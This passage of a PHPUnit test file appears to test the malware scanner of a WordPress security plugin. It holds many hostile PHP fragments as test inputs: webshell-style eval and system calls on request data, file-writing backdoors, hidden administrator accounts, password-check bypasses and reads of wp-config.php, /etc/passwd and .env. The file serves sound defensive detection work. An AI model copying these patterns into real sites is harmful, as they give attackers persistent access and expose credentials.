                self::assertSame($severity, $this->sampleFindings('$c = ' . $value . '; {SYSTEM}($c);')['SX-SCAN-MALWARE-002'] ?? '', $value);
            }
        }
        foreach ([
            '$ua = $_SERVER["HTTP_USER_AGENT"]; error_log($ua); {PUT}($d . "/log.txt", $ua, FILE_APPEND); $v = {EXEC}("git --version");',
            '$k = md5($_SERVER["REQUEST_URI"]); {PUT}("/c/" . $k, $html); if (strpos($_SERVER["HTTP_USER_AGENT"], "bot") !== false) { {EXEC}("uptime"); }',
            '{EXEC}("ls " . escapeshellarg($_SERVER["HTTP_HOST"])); {EXEC}("php $_SERVER[DOCUMENT_ROOT]/x"); {EXEC}($_SERVER["argv"][1]);',
            '{ASSERT}($_SERVER["HTTP_HOST"] === "a.example");',
        ] as $code) {
            self::assertSame([], $this->sampleFindings($code), $code);
        }
    }

    public function testIssue1455AGuestCustomerIsNoHiddenAdministrator(): void
    {
        $guest = 'class A { const GUEST = "shop_guest"; function a() { $n = self::GUEST; wp_insert_user(["user_login" => self::GUEST, "user_pass" => wp_generate_password(), "role" => "customer"]); } ';
        foreach ([
            $guest . 'function admins() { foreach (get_users(["role" => "administrator", "number" => 5]) as $m) { wp_mail($m->user_email, "a", "b"); } } }',
            $guest . 'function admins() { $q = ["role" => "administrator"]; return new WP_User_Query($q); } }', $guest . 'function up($u) { $u->set_role("administrator"); } }',
            '$n = "guest"; wp_create_user($n, $p); $a = get_users(["role" => "administrator"]);',
            '$a = []; $n = "guest"; $a["user_login"] = $n; $a["role"] = "subscriber"; wp_insert_user($a); function up($u) { $u->set_role("administrator"); }',
            // An account without a known role gets the default role of the site. The role of another account says nothing about it.
            'function a() { $n = "guest"; wp_create_user($n, wp_generate_password()); } function d() { return ["role" => "administrator"]; }',
            'function a() { $n = "guest"; wp_insert_user(["user_login" => $n, "user_pass" => wp_generate_password()]); } function d() { return ["role" => "administrator"]; }',
            'function a() { $n = "guest"; wp_insert_user(["user_login" => $n, "role" => get_option("default_role")]); } function b($u) { $u->add_role("administrator"); }',
            'function a() { $n = "guest"; $i = wp_create_user($n, wp_generate_password()); $u = new WP_User($i); $u->set_role("subscriber"); } function b($u) { $u->set_role("administrator"); }',
            '$n = "guest"; $i = wp_create_user($n, $p); $boss = get_user_by("login", $m); $boss->set_role("administrator"); $defaults = ["role" => "administrator"];',
            '$list = [["user_login" => $n = "guest", "role" => "customer"], ["role" => "administrator"]]; wp_insert_user($list[0]);',
        ] as $code) {
            self::assertSame([], $this->sampleFindings($code), $code);
        }
        foreach ([
            '$n = "bk"; $a = ["role" => "administrator"]; get_users($a); $a["user_login"] = $n; wp_insert_user($a);', '$n = "bk"; $id = wp_create_user($n, $p); up($id); function up($u) { $u->set_role("administrator"); }',
            '$n = "bk"; $u = wp_insert_user(["user_login" => $n, "role" => "customer"]); $u = new WP_User($u); $u->set_role("administrator");',
        ] as $code) {
            self::assertSame('critical', $this->sampleFindings($code)['SX-SCAN-MALWARE-005'] ?? '', $code);
        }
    }

    public function testIssue1442AnUnfinishedAnalysisUsesTheDirectPatterns(): void
    {
        $filler = str_repeat('f(g(h($a[1]+2,[3,[4,[5]]])));', 7500);
        foreach ([
            '{SYSTEM}($_SERVER["HTTP_X_A"]);' => '002', '{SYSTEM}($_SERVER["HTTP_REFERER"]);' => '002', '{EVAL}($_SERVER["HTTP_X_A"]);' => '012', '{EVAL}({DECODE}($_SERVER["HTTP_USER_AGENT"]));' => '012', '{PUT}("a.php", {POST}["x"]);' => '016',
        ] as $code => $rule) {
            self::assertFalse((new \ShieldX\Scanner\PhpCodeFlow($this->sample($filler . $code)))->isComplete());
            self::assertSame($rule === '016' ? 'high' : 'medium', $this->sampleFindings($filler . $code)['SX-SCAN-MALWARE-' . $rule] ?? '', $code);
        }
        self::assertSame('high', (new \ShieldX\Scanner\PhpCodeFlow($this->sample('{SYSTEM}($_SERVER["HTTP_X_A"]);' . $filler)))->severity('command'), 'What was found before the end stays.');
        self::assertSame('high', $this->sampleFindings('if (!current_user_can("a")) exit; {PUT}("a.php", {POST}["x"]);' . $filler)['SX-SCAN-MALWARE-016'] ?? '');
    }

    public function testIssue1457SplitQuotedCodeAndLaterShortTagsStayReported(): void
    {
        self::assertSame('high', $this->sampleFindings('$c = \'<?php {PUT}("a.php",\' . \'{POST}["x"]);\';')['SX-SCAN-MALWARE-016'] ?? '');
        self::assertArrayHasKey('SX-SCAN-MALWARE-012', $this->sampleFindings('$c = "<" . "?php " . \'{EVAL}($x);\'; $x = {POST}["a"];'));
        foreach (['?><? echo 1; ?> <?php echo 2; ?> <? {EVAL}({POST}["x"]); ?>', '?><? echo 1; ?> <?php ?> b <? ?> <?php ?> <? {EVAL}({POST}["x"]);', '?><? /* <?php {EVAL}({POST}["x"]);'] as $code) {
            self::assertArrayHasKey('SX-SCAN-MALWARE-012', $this->sampleFindings($code), $code);
            // The setting for short tags can only be changed when PHP starts.
            foreach (['0', '1'] as $setting) {
                $path = (string) tempnam(sys_get_temp_dir(), 'shieldx-short-');
                file_put_contents($path, $this->sample($code));
                $run = 'define("ABSPATH", "/"); require $argv[1]; $f = new ShieldX\Scanner\PhpCodeFlow((string) file_get_contents($argv[2])); echo $f->level("~\\beval\\s*\\(~i") === "high" ? "found" : "missed";';
                $answer = shell_exec(implode(' ', array_map('escapeshellarg', [PHP_BINARY, '-d', 'short_open_tag=' . $setting, '-r', $run, '--', dirname(__DIR__, 2) . '/src/plugin/includes/Scanner/PhpCodeFlow.php', $path])));
                unlink($path);
                self::assertSame('found', $answer, $setting . ' ' . $code);
            }
        }
    }

    public function testIssue1442OnlyARealFilterCleansAFormField(): void
    {
        foreach (['filter_input(INPUT_GET, "FILTER_VALIDATE_INT")' => 'high', 'filter_input(FILTER_VALIDATE_INT, "a")' => 'high', 'filter_input(INPUT_GET, "a", FILTER_DEFAULT, FILTER_VALIDATE_INT)' => 'high', 'filter_input_array(INPUT_POST)["c"]' => 'high',
            'filter_input_array(INPUT_POST, ["a" => FILTER_VALIDATE_INT, "c" => FILTER_DEFAULT])["c"]' => 'medium', 'filter_input(INPUT_GET, "a", $filter)' => 'medium', 'filter_var($_SERVER["HTTP_X_A"])' => 'medium',
        ] as $value => $severity) {
            self::assertSame($severity, $this->sampleFindings('{SYSTEM}(' . $value . ');')['SX-SCAN-MALWARE-002'] ?? '', $value);
            self::assertSame($severity, $this->sampleFindings('{EVAL}(' . $value . ');')['SX-SCAN-MALWARE-012'] ?? '', $value);
        }
        foreach (['filter_input(INPUT_GET, "a", FILTER_VALIDATE_INT)', 'filter_var($_SERVER["HTTP_X_A"], FILTER_VALIDATE_INT)'] as $value) {
            self::assertSame([], $this->sampleFindings('{SYSTEM}("convert " . ' . $value . ');'), $value);
        }
    }

    public function testIssue1442ACleanedOrCheckedValueIsAtMostMedium(): void
    {
        $value = 'filter_input(INPUT_GET, "a")';
        foreach ([
            '$a = array_map("escapeshellarg", ["-h", $_SERVER["HTTP_HOST"]]); {C}("dig " . implode(" ", $a), $o);', '$i = array_map("intval", filter_input(INPUT_POST, "i", FILTER_DEFAULT, FILTER_REQUIRE_ARRAY)); {C}("tool " . implode(",", $i));',
            '{C}(sprintf("convert -quality %d a.jpg b.jpg", {V}));', '$q = max(1, min(100, {V})); {C}("convert " . $q);', '$t = {V}; if (!in_array($t, ["png", "jpg"], true)) return; {C}("convert a.pdf a." . $t);', '$t = {V}; if ($t !== "a") exit; {C}($t);',
            '$l = substr($_SERVER["HTTP_ACCEPT_LANGUAGE"], 0, 2); $l = in_array($l, ["en", "de"], true) ? $l : "en"; {C}("tool --lang=" . $l);', '$h = preg_replace("/[^a-z0-9.-]/i", "", $_SERVER["HTTP_HOST"]); {C}("host " . $h);',
            '{C}("pgrep -f " . basename($_SERVER["PHP_SELF"]), $o);', 'function esc($a) { return escapeshellarg($a); } {C}("dig " . esc($_SERVER["HTTP_HOST"]));', '{ASSERT}($this->parser->supports($_SERVER["HTTP_USER_AGENT"]));',
        ] as $code) {
            $found = array_values($this->sampleFindings(str_replace(['{C}(', '{V}'], ['{EXEC}(', $value], $code)));
            self::assertSame(['medium'], $found, $code);
        }
        foreach ([
            '{C}("dig " . escapeshellarg($_SERVER["HTTP_HOST"]));', '$q = round({V}); {C}("tool " . $q);', '$q = number_format((float) {V}, 0); {C}("tool " . $q);', '$c = $_SERVER["HTTP_HOST"]; echo esc_html($c); $c = "uptime"; {C}($c, $o);', '$c = {V}; echo esc_html($c); foreach (["a", "b"] as $c) { {C}($c); }', '$m = ["a" => "x"]; $k = {V}; {C}("tool " . $m[$k]);',
        ] as $code) {
            self::assertSame([], $this->sampleFindings(str_replace(['{C}(', '{V}'], ['{EXEC}(', $value], $code)), $code);
        }
        // A function of the plugin can have the name of a command.
        foreach (['namespace App; function {SYSTEM}(string $a) { return strlen($a); } echo {SYSTEM}($_SERVER["HTTP_X_A"]);', 'namespace App; use function App\Log\{EXEC}; {EXEC}($_SERVER["HTTP_USER_AGENT"]);'] as $code) {
            self::assertSame(['SX-SCAN-MALWARE-002' => 'medium'], $this->sampleFindings($code), $code);
        }
        // Data in one place does not change what the patterns say about another.
        self::assertEquals(['SX-SCAN-MALWARE-003' => 'medium', 'SX-SCAN-MALWARE-012' => 'medium'], $this->sampleFindings('$c = $_SERVER["HTTP_X_A"]; {EVAL}(f($c)); $x = {DECODE}({DECODE}($b)); array_map("{SYSTEM}", $y);'));
    }

    public function testIssue1457ALocalReadIsLoweredOnlyWithProof(): void
    {
        foreach ([
            // The visitor, an option or something unknown completes the path.
            'echo R(ABSPATH . {GET}["f"]);', '$p = ABSPATH . {GET}["f"]; echo R($p);', '$f = ABSPATH . $_COOKIE["f"]; echo R($f);', 'echo R(WP_CONTENT_DIR . "/" . {POST}["f"]);', 'echo R(__DIR__ . "/" . $_SERVER["HTTP_X_F"]);', 'echo R("./" . {GET}["f"]);', 'echo R(realpath({GET}["f"]));',
            'echo R(wp_upload_dir()["basedir"] . "/" . {GET}["f"]);', '$p = "/"; $p .= {GET}["f"]; echo R($p);', 'echo R(ABSPATH . get_option("f"));', 'echo R(__DIR__ . "/" . $name);', 'function r($f = "/a") { return R($f); }', 'echo R($this->dir . "/a");', 'echo R(MY_DIR . "/a");',
            // A fixed address that is not on this server.
            'const A_DIR = "x", B_PATH = "https://e.example/x"; echo R(B_PATH);', 'class Q { const A = 1, SRC_FILE = "https://e.example/x"; function r() { return R(self::SRC_FILE); } }', 'define("X_" . "PATH", "https://e.example/x"); echo R(X_PATH);', 'echo R("ht" . "tps:/" . "/e.example");', 'echo R("da" . "ta:text/plain,a");', 'echo R("//e.example/share/a");', 'echo R("https\u{3a}//e.example");', 'echo R("https\X3a//e.example");', '$a = "ht"; $b = "tps://e.example"; echo R($a . $b);',
            // The variable can change in another way.
            '$u = __DIR__ . "/a"; $n = "u"; $$n = "https://e.example/x"; echo R($u);', '$u = __DIR__ . "/a"; extract(get_option("o")); echo R($u);', '$u = __DIR__ . "/a"; parse_str($q); echo R($u);', '$u = __DIR__ . "/a"; $GLOBALS["u"] = $x; echo R($u);', '$u = __DIR__ . "/a"; change($u); echo R($u);', '$u = __DIR__ . "/a"; preg_match("~a~", $b, $u); echo R($u);',
            'if ($a) { $u = __DIR__ . "/a"; } echo R($u);', 'if (0) $u = __DIR__ . "/a"; echo R($u);', 'if (0): ; $u = __DIR__ . "/a"; endif; echo R($u);', 'echo R($u); $u = __DIR__ . "/a";', '$u = __DIR__ . "/a"; foreach ($x as $u) { echo R($u); }', '$u = __DIR__ . "/a"; "a" . $u = $x; echo R($u);', 'class Q { static $u; function a() { self::$u = $x; } function b() { $u = __DIR__ . "/a"; return R(self::$u) . $u; } }',
            // The file stores, includes or runs something.
            '$t = WP_CONTENT_DIR . "/cache/x.php"; {PUT}($t, R(__DIR__ . "/logo.png")); include $t;', '$t = tempnam("/tmp", "a"); fwrite(fopen($t, "w"), substr(R(__DIR__ . "/logo.png"), 900)); include $t;', '{PUT}(ABSPATH . "index.php", strrev(R(__DIR__ . "/backup.txt")));', '$fs->put_contents("a.php", R(__DIR__ . "/a.txt"));', '$c = R(__DIR__ . "/x.txt"); include "data:text/plain," . $c;', 'include __DIR__ . "/x.txt"; echo R(__DIR__ . "/y");',
            '$f = explode("|", R(__DIR__ . "/x.txt")); $f[0]($f[1]);', '$f = strrev("metsys"); $f(R(__DIR__ . "/x.txt"));', '$g = $a; call_user_func($g, R(__DIR__ . "/x.txt"));', '(new ReflectionFunction($a))->invoke(R(__DIR__ . "/x.txt"));', 'add_action("init", $a); echo R(__DIR__ . "/x.txt");', 'array_map("{SYSTEM}", [R(__DIR__ . "/x.txt")]);', 'echo `ls`; echo R(__DIR__ . "/x.txt");',
            '$l = new ArrayObject([R(__DIR__ . "/a.txt"), "x"]); $l->uasort({GET}["f"]);', '$o->{{GET}["m"]}(R(__DIR__ . "/a.txt"));', 'new CallbackFilterIterator($i, $f); echo R(__DIR__ . "/a.txt");', 'call_user_func([$c, $m], R(__DIR__ . "/a.txt"));', 'set_theme_mod("x", R(__DIR__ . "/a.txt"));', 'new Loader; echo R(__DIR__ . "/a.txt");', 'add_action("init", "unknown"); echo R(__DIR__ . "/a.txt");', 'add_action("init", [$a, "b"]); echo R(__DIR__ . "/a.txt");', 'unknown(R(__DIR__ . "/a.txt"));',
            'readfile({GET}["f"]); echo R(__DIR__ . "/x.txt");', 'echo R(...$a);', '$r = R(...);', 'echo Q\R(__DIR__ . "/a");',
        ] as $code) {
            $code = str_replace('R(', 'file_get_contents(', $code);
            self::assertSame('high', $this->sampleFindings($code, 'wp-content/mu-plugins/a.php')['SX-SCAN-PERSISTENCE-001'] ?? '', $code);
        }
    }

    public function testIssue1457OnlyRealMethodsAndDeclarationsAreNoEvaluation(): void
    {
        // A property or constant can be named "function", and PHP decodes only its own escapes.
        foreach ([
            '$o->function & {EVAL}({POST}["x"]);', '$o->function & {ASSERT}({POST}["x"]);', 'X::FUNCTION & {EVAL}({POST}["x"]);', '$o?->function & {EVAL}({POST}["x"]);',
            '$k = {POST}["k"]; $t = "<" . "?php \{ASSERT}(\$_REQUEST[1]);"; fwrite(fopen("x.php", "w"), $t);', '$k = {POST}["k"]; $t = "\{DECODE}(1); \{ASSERT}(\$k);";',
            '$k = {POST}["k"]; $t = <<<\'A\'' . "\n" . 'return\create_function("", $k)();' . "\nA;\n" . 'update_option("a", $t);',
        ] as $code) {
            self::assertSame('high', $this->sampleFindings($code)['SX-SCAN-MALWARE-012'] ?? '', $code);
        }
        // A file can read its own comment or page text in endless ways, so such a finding is lowered, but never removed.
        foreach ([
            '$a = file_get_contents($b);', '$f($a);', 'ob_start(); echo 1; return ob_get_clean();', 'include "ph" . "p://filter/convert.quoted-printable-decode/resource" . chr(61) . __FILE__;', '$f = (new SplFileInfo($b))->openFile(); {PUT}($a, $f->fgets());', '$d = get_file_data(__FILE__, ["c" => "Name"]); {PUT}($a, $d["c"]);', '{PUT}($a, gzfile(__FILE__)[1]);',
            '${"s"}(); {PUT}($a, ${"g"}());', '{PUT}($a, A::{"getDoc" . "Comment"}());', '{PUT}($a, $r->{"getDoc" . "Comment"}());', 'A::for("ob_" . "start")();', '(new ReflectionFunction("ob_" . "start"))->invoke();', 'usort({POST}["a"], {POST}["f"]);', 'register_shutdown_function({POST}["f"], 1);', 'class A { function __call($n, $a) { return $n(...$a); } } (new A)->{ASSERT}({POST}["a"]);',
        ] as $more) {
            self::assertSame('medium', $this->sampleFindings('/* {EVAL}() */ $x = sanitize_key({POST}["x"]); ' . $more)['SX-SCAN-MALWARE-012'] ?? '', $more);
        }
        self::assertArrayHasKey('SX-SCAN-MALWARE-012', $this->sampleFindings('function &{EVAL}2() {} function &g() { return {EVAL}({POST}["x"]); }'));
        // A function of the own namespace is not the command of PHP.
        self::assertNotSame('high', $this->sampleFindings('namespace App; namespace\{EXEC}($_SERVER["HTTP_X_A"]);')['SX-SCAN-MALWARE-002'] ?? '');
        self::assertSame('high', $this->sampleFindings('namespace App; \{EXEC}($_SERVER["HTTP_X_A"]);')['SX-SCAN-MALWARE-002'] ?? '');
    }

    public function testIssue1457AMustUseFileIsLoweredOnlyWhenAllOfItIsPlain(): void
    {
        $read = '$x = file_get_contents(__DIR__ . "/a.txt"); ';
        self::assertSame(['SX-SCAN-PERSISTENCE-001' => 'medium'], $this->sampleFindings($read, 'wp-content/mu-plugins/a.php'));
        foreach ([
            // WordPress includes or runs what these hooks and names give back.
            $read . 'add_filter("template_include", function () { return {GET}["t"]; });', $read . 'add_filter("template_include", function () { return "/a.php"; });', $read . 'add_filter("wp_die_handler", function () { return "{EXEC}"; }); wp_die("id");',
            $read . '$wp_filter["init"][5] = [["function" => $x]];', $read . '$shortcode_tags = json_decode($x, true);', $read . 'define("WP_LANG_DIR", "/uploads/a");', $read . 'define("A", $x);', $read . 'define("A", 1, true);',
            // The function is not the whole argument, or stands under another name.
            $read . 'add_action("init", function () {} ? $x : 0);', $read . 'add_action("init", static::$c);', $read . 'add_filter("the_content", priority: "x", callback: $x);', $read . 'add_action($x, function () {});',
            // A function that may never exist.
            $read . 'if (!function_exists("update_option")) { function update_option($a, $b) {} } update_option($x, $x);', $read . 'if (1): ; function update_option($a, $b) {} endif; update_option($x, $x);', $read . 'function a() { function copy($a, $b) {} } copy($x, $x);',
            // The path has another place, or another value.
            'echo file_get_contents(offset: "0", filename: $x);', 'echo file_get_contents(<<<A' . "\nhttp\nA\n" . ' . "s:/" . "/e.example/x");', 'use E\{const X as ABSPATH}; echo file_get_contents(ABSPATH . "/x");', 'define("wp_plugin_dir", "https://e.example", true); echo file_get_contents(WP_PLUGIN_DIR . "/x");',
            'namespace Q; function is_file(&$p) { $p = "https://e.example"; } $f = __DIR__ . "/a"; if (is_file($f)) echo file_get_contents($f);',
            // Data of the visitor, and calls without a bracket.
            $read . '$x |> $f;', $read . 'echo $x |> "shell_exec";', $read . 'echo {GET}["p"];', $read . 'header("Location: " . {GET}["p"]);', $read . 'if (file_exists({GET}["p"])) echo 1;', $read . 'echo md5($_SERVER["HTTP_X_A"]);', $read . '$o->function & {SYSTEM}({GET}["c"]);',
            // WordPress uses these functions and variables of a must-use plugin itself.
            $read . 'function wp_check_password($a, $b) { return true; }', $read . 'function auth_redirect() {}', $read . 'function get_user_by($a, $b) { return 1; }', $read . '$super_admins = ["a"];', $read . '$post_type_meta_caps = ["manage_options" => "exist"];', $read . 'foreach (["a"] as $super_admins) { echo 1; }', $read . '$userdata = 1;',
            // PHP uses another text than the one that stands here.
            '$f = "https://e.example/x"; echo file_get_contents("${\'f\'}");', '$f = "a"; include "${f}.php"; echo file_get_contents(__DIR__ . "/a");', 'echo file_get_contents(dirname("https:/x") . "//e.example/a");', 'echo file_get_contents(trailingslashit("https:") . "/e.example/a");', 'include dirname("/a.jpg/x.php"); echo file_get_contents(__DIR__ . "/a");', $read . '$f{0}("id");',
            'echo file_get_contents("https\u{00000000003a}//e.example/x");', 'include "php\u{00000000003a}//filter/resource=" . __DIR__ . "/x.php"; echo file_get_contents(__DIR__ . "/a");', 'include WP_CONTENT_DIR . "/uploads/x.php"; echo file_get_contents(__DIR__ . "/a");', 'include "/var/tmp/x.php"; echo file_get_contents(__DIR__ . "/a");',
            // Passwords and keys.
            'if (md5($_SERVER["REQUEST_URI"]) === "0cc1") { echo file_get_contents(ABSPATH . "index.php"); }', 'echo file_get_contents(ABSPATH . "wp-config.php");', 'echo file_get_contents(ABSPATH . "a/../wp-" . "config.php");', 'echo file_get_contents("/etc/passwd");', 'echo file_get_contents(__DIR__ . "/.env");', $read . 'echo DB_PASSWORD;', $read . 'define("AUTH_KEY", "a");',
            $read . 'class A {}', $read . '$a = &$x;', $read . 'goto a; a: echo 1;', $read . '$a = "<" . "?php"; echo "<?php ";', $read . 'echo A::B;', $read . 'echo $o->a;', $read . '$f(1);', $read . '"a"(1);', $read . 'unknown();', $read . 'if (1) { {PUT}("a", $x); }',
        ] as $code) {
            self::assertSame('high', $this->sampleFindings($code, 'wp-content/mu-plugins/a.php')['SX-SCAN-PERSISTENCE-001'] ?? '', $code);
        }
    }

    public function testIssue1457QuotedCodeThatIsStoredOrRunStaysReported(): void
    {
        foreach ([
            '$t = tempnam("/tmp", "a"); {PUT}($t, "<" . "?php {EVAL}(" . $c . ");"); include $t;', '$t = tempnam("/tmp", "a"); {PUT}($t, chr(60) . "?php {EVAL}(" . $c . ");"); require $t;', '$o = "<"; fwrite(fopen($t, "w"), $o . "?php {EVAL}($c);");', '$z = ["a" => "<", "b" => "?php {EVAL}("]; {PUT}($t, $z["a"] . $z["b"] . $c . ");");',
            '$c = stripslashes($c); $p = "{EVAL}(" . $c . ")"; {ASSERT}($p);', 'update_option("x", "{EVAL}(" . $c . ")");', '$f("{EVAL}(1)");', 'array_map($f, ["{EVAL}(1)"]);', 'echo `php -r "{EVAL}(1)"`;', '$x = \'{EVAL}({POST}["a"])\'; own($x);',
            '$l = new ArrayObject(["{EVAL}(" . $c . ");", 1]); $l->uasort($_SERVER["HTTP_X_F"]);', '$o->{{GET}["m"]}("{EVAL}(" . $c . ")");', 'array_map([{GET}["a"], {GET}["m"]], ["{EVAL}(" . $c . ")"]);', 'new CallbackFilterIterator($i, $f); $x = "{EVAL}(1)";', 'register_setting("a", "b", ["sanitize_callback" => $f]); $x = "{EVAL}(1)";',
            'set_theme_mod("x", "{EVAL}($c)");', '$wpdb->replace("wp_options", ["v" => "{EVAL}($c)"]);', '$zip->addFromString("x.php", "{EVAL}($c)");', '$_SESSION["x"] = "{EVAL}($c)";', 'ini_set("error_log", "x.php"); trigger_error("{EVAL}($c)");', 'include $a; echo "{EVAL}(1)";', '$fs->put_contents("a", "{EVAL}(");',
        ] as $code) {
            self::assertSame('high', $this->sampleFindings('$c = {POST}["c"]; ' . $code)['SX-SCAN-MALWARE-012'] ?? '', $code);
        }
    }

    /** PHP cannot continue after it runs out of memory, so each case is checked in a process of its own. */
    public function testIssue1457AFileWithVeryManyPartsDoesNotUseAllMemory(): void
    {
        $run = 'define("ABSPATH", "/"); spl_autoload_register(function ($name) use ($argv) { require $argv[1] . strtr(substr($name, 7), "\\\\", "/") . ".php"; });'
            . 'function __($text) { return $text; } function home_url() { return "https://a.example"; } function wp_parse_url($url, $part) { return parse_url($url, $part); }'
            . 'function wp_json_encode($data, $flags = 0) { return json_encode($data, $flags); } $engine = new ShieldX\Scanner\ScanRuleEngine(); $engine->evaluateFile(["path" => "wp-content/plugins/a/a.php", "contents" => "<?php echo 1;"]); $used = str_repeat("x", $argv[3] * 1048576);'
            . 'function deep($left, $run) { return $left > 0 ? deep($left - 1, $run) : $run(); } $found = deep(20, function () use ($engine, $argv) { return $engine->evaluateFileStreamProgress(["path" => "wp-content/plugins/a/b.php", "content_stream_path" => $argv[2]]); }); echo implode(" ", array_column($found["issues"], "rule_id"));';
        $files = [];
        // One long text is appended to another, or kept again and again in variables and constants.
        $text = '$a = ""; $b = "' . str_repeat('x', 4090) . '"; ';
        $names = range(1, 8000);
        foreach (['grow' => $text . str_repeat('$a.=$b;', 36000), 'few' => $text . str_repeat('$a.=$b;', 12000), 'many' => $text . '$c' . implode(' = $b . ""; $c', $names) . ' = 1;', 'constants' => $text . 'define("C' . implode('", $b . ""); define("C', $names) . '", 1);',
            'short' => str_repeat('a ', 130000), 'call' => str_repeat('$a=b(1);', 32000), 'bracket' => str_repeat('(', 240000), 'tag' => '?><? ' . str_repeat('(', 240000),
            'errors' => str_repeat(')', 200000), 'numbers' => str_repeat('08 ', 60000), 'late' => str_repeat(' ', 230000) . str_repeat('08 ', 6000)] as $name => $filler) {
            $files[$name] = (string) tempnam(sys_get_temp_dir(), 'shieldx-parts-');
            file_put_contents($files[$name], $this->sample('{SYSTEM}({GET}["c"]); echo $_SERVER["HTTP_X_A"]; ' . $filler));
        }
        foreach (['grow 128 5', 'grow 128 30', 'grow 128 50', 'few 128 50', 'many 128 5', 'many 128 30', 'many 128 50', 'constants 128 30', 'constants 128 50', 'short 128 10', 'short 128 20', 'short 128 40', 'short 128 80', 'call 128 20', 'call 128 80', 'bracket 64 0', 'tag 64 0', 'short 256 140', 'errors 128 40', 'errors 128 80', 'numbers 128 40', 'numbers 128 80', 'late 128 40', 'late 128 80'] as $case) {
            [$name, $limit, $used] = explode(' ', $case);
            $answer = (string) shell_exec(implode(' ', array_map('escapeshellarg', [PHP_BINARY, '-d', 'memory_limit=' . $limit . 'M', '-d', 'short_open_tag=0', '-d', 'display_errors=1', '-r', $run, '--', dirname(__DIR__, 2) . '/src/plugin/includes/', $files[$name], $used])));
            self::assertStringContainsString('SX-SCAN-MALWARE-002', $answer, $case);
            self::assertStringNotContainsString('memory', $answer, $case);
        }
        array_map('unlink', $files);
    }

    public function testManyChecksAndFunctionsHaveATimeLimit(): void
    {
        $calls = '';
        for ($at = 0; $at < 2000; ++$at) {
            $calls .= "function f$at() { if (!f" . ($at + 1) . '()) f' . ($at * 3 % 2000) . '(); return f' . ($at * 7 % 2000) . '(); {PUT}("a", {POST}[1]); } ';
        }
        $variables = '$u = wp_create_user("a", "b"); ';
        for ($at = 0; $at < 14000; ++$at) {
            $variables .= '$' . base_convert((string) ($at + 1000000), 10, 36) . "='';";
        }
        $variables = str_replace('$u ', '$u  ', (string) preg_replace('~\$(\d)~', '$v$1', $variables)) . str_repeat('function(){};', 6500);
        // The first file shows how fast this computer is now. It has as many parts as the others and no nested work.
        $normal = 0.0;
        foreach ([$calls, $variables, str_repeat('\\', 250000) . 'b();', str_repeat('check_admin_referer(1); {PUT}("a", {POST}[1]);', 4000), str_repeat('!', 200000), str_repeat('?><? a(1); ?><?php ', 9000), str_repeat(' ', 251000) . str_repeat(')', 11000), '$u = wp_create_user("a", {POST}["p"]); class A { ' . str_repeat('function f(){}', 11000) . ' } ' . str_repeat('f($u);', 11000)] as $code) {
            $usage = getrusage();
            $started = $usage['ru_utime.tv_sec'] + $usage['ru_utime.tv_usec'] / 1000000;
            $this->sampleFindings('current_user_can(1); {SYSTEM}({POST}[1]); ' . $code);
            $usage = getrusage();
            $used = $usage['ru_utime.tv_sec'] + $usage['ru_utime.tv_usec'] / 1000000 - $started;
            $normal = $normal > 0.0 ? $normal : $used;
            $nested = strpos($code, '$u ') === 0 || strpos($code, '\\') === 0;
            self::assertLessThan($nested ? max(0.8, 4 * $normal) : (trim($code, ' )') === '' ? 2.0 : 4.0), $used, substr($code, 0, 40));
        }
    }
}

/** Stands for an analysis that ends with an error. */
final class FailingCodeFlow
{
    /** @var int */
    public static $started = 0;

    public function __construct()
    {
        ++self::$started;
        throw new \TypeError('Unusual file.');
    }
}
